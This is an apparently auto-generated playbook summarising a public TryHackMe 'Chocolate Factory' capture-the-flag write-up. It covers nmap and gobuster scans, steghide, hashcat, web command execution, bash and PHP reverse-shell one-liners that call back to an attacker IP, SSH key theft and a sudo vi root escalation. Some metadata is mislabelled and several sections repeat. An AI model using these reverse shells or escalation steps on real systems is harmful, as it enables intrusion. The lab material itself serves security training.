# Chocolate factory

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A8CA936F7D082823`
> Repository: xnomas/TryHackMe-Writeups
> Original path: Chocolate_Factory/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Chocolate_Factory/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

I tend to start with an nmap scan, rustscan is a great "alternative" (it also uses nmap)

## Concept

I tend to start with an nmap scan, rustscan is a great "alternative" (it also uses nmap)

## Objective

Reproduce the documented solution for Chocolate factory and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- NMAP
- Steganography
- Hash cracking
- WEB

## Tools

nmap, gobuster, netcat, python, strings, file, steghide, hashcat

## Phases

### analysis: NMAP

nmap -sC -sV -vv -oN nmap.txt {target_ip} Let's break it down: sC starts nmap with default scripts, and yes! Nmap has an NSE scripting engine. Very cool sV makes nmap enumerate services for their versions vv sets the output to very verbose oN nmap.txt writes a log to nmap.txt Output: (this one will be massive) So yeah... alot of these are dead ends probably. So which returned fine?

**Expected:** 21/tcp  open  ftp        syn-ack ttl 63 vsftpd 3.0.3
|_auth-owners: ERROR: Script execution failed (use -d to debug)
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-rw-r--    1 1000     1000       208838 Sep 30 14:31 gum_room.jpg
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:{target_ip}
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp  open  ssh        syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
|_auth-owners: ERROR: Script execution failed (use -d to debug)
| ssh-hostkey: 
|   2048 16:31:bb:b5:1f:cc:cc:12:14:8f:f0:d8:33:b0:08:9b (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCuEAWoQHbW+vehIUZLTiJyXKjUAAJP0sgW/P0LHVaf4C5+1oEBXcDBBZC7SoL6MTMYn8zlEfhCbjQb7A/Yf
...
21 ftp
80 http
22 ssh

### analysis: Steganography

Use steghide: cat b64.txt | base64 -d and that gives us a limited /etc/passwd output!

```bash
steghide --extract -sf gum_room.jpg
Enter passphrase:
wrote extracted data to "b64.txt".
```

**Expected:** charlie:$6$CZJnCPeQWp9/jpNx$khGlFdICJnr8R3JC/jTR2r7DrbFLp8zq8469d3c0.zuKN4se61FObwWGxcHZqO2RJHkkL1jjPYeeGyIJWE82X/:18535:0:99999:7:::

### analysis: Hash cracking

I couldn't crack this in a reasonable time space, so if you don't have an OpenCL GPU try the web based method :)*

```bash
hashcat --force -a 0 -m 1800 hash /usr/share/wordlists/rockyou.txt
```

### analysis: WEB

At the same time I looked at the website and ran gobuster:

**Expected:** $ ~/go/bin/gobuster dir -u http://$IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 20 -x php

===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}
[+] Threads:        20
[+] Wordlist:       /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Extensions:     php
[+] Timeout:        10s
===============================================================
2021/01/25 14:56:35 Starting gobuster
===============================================================
/home.php (Status: 200)

### analysis: home.php

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```bash
cat key_rev_key // and then Ctrl + U to view source
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### analysis: home.php (command 2)

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```bash
cat validate.php
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### analysis: home.php (command 3)

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```php
window.location='home.php'";
	}
	else{
		echo "alert('Incorrect Credentials');";
		echo "window.location='index.html'";
	}
?>
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### exploitation: Reverse shell

Hey, since we have command execution, lets actually get on the machine: and start a netcat listener: nc -lvnp 8888. Perfect! We are www-data! Now ofcourse, you could have skipped the whole thing and go straight for reverse shell, but I like to play around :)

```bash
bash -i >& /dev/tcp/YOUR_VPN_IP/8888 0>&1
```

### exploitation: Reverse shell (command 2)

Hey, since we have command execution, lets actually get on the machine: and start a netcat listener: nc -lvnp 8888. Perfect! We are www-data! Now ofcourse, you could have skipped the whole thing and go straight for reverse shell, but I like to play around :)

```php
php -r '$sock=fsockopen("YOUR_VPN_IP",8888);$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);'
```

### analysis: USER

So how do we get to charlie? We have a password, but nope, not right. Look into his /home/ directory. We cannot access the user.txt flag, but we can get the ssh private key. Get it back to your machine (I just used cat and literally copied the output to a file id_rsa) and then: And bang we are charlie! Get your flag and time to look at privesc.

```bash
chmod 600 id_rsa
ssh charlie@$IP -i id_rsa
```

**Expected:** output to a file id_rsa) and then: And bang we are charlie! Get your flag and time to look at privesc.

### privilege_escalation: Privesc

Run id and we get the following output: Do the following:

```bash
charlie@chocolate-factory:/home/charlie$ sudo -l
Matching Defaults entries for charlie on chocolate-factory:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User charlie may run the following commands on chocolate-factory:
    (ALL : !root) NOPASSWD: /usr/bin/vi
```

**Expected:** charlie@chocolate-factory:/home/charlie$ id
uid=1000(charlie) gid=1000(charley) groups=1000(charley),0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
...
$ sudo vi

// press ESC and then type ':!/bin/bash -p'

### analysis: root.py

Cool, we have a function, run it! python root.py

**Expected:** Enter the key:

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `Chocolate_Factory/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Chocolate_Factory/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
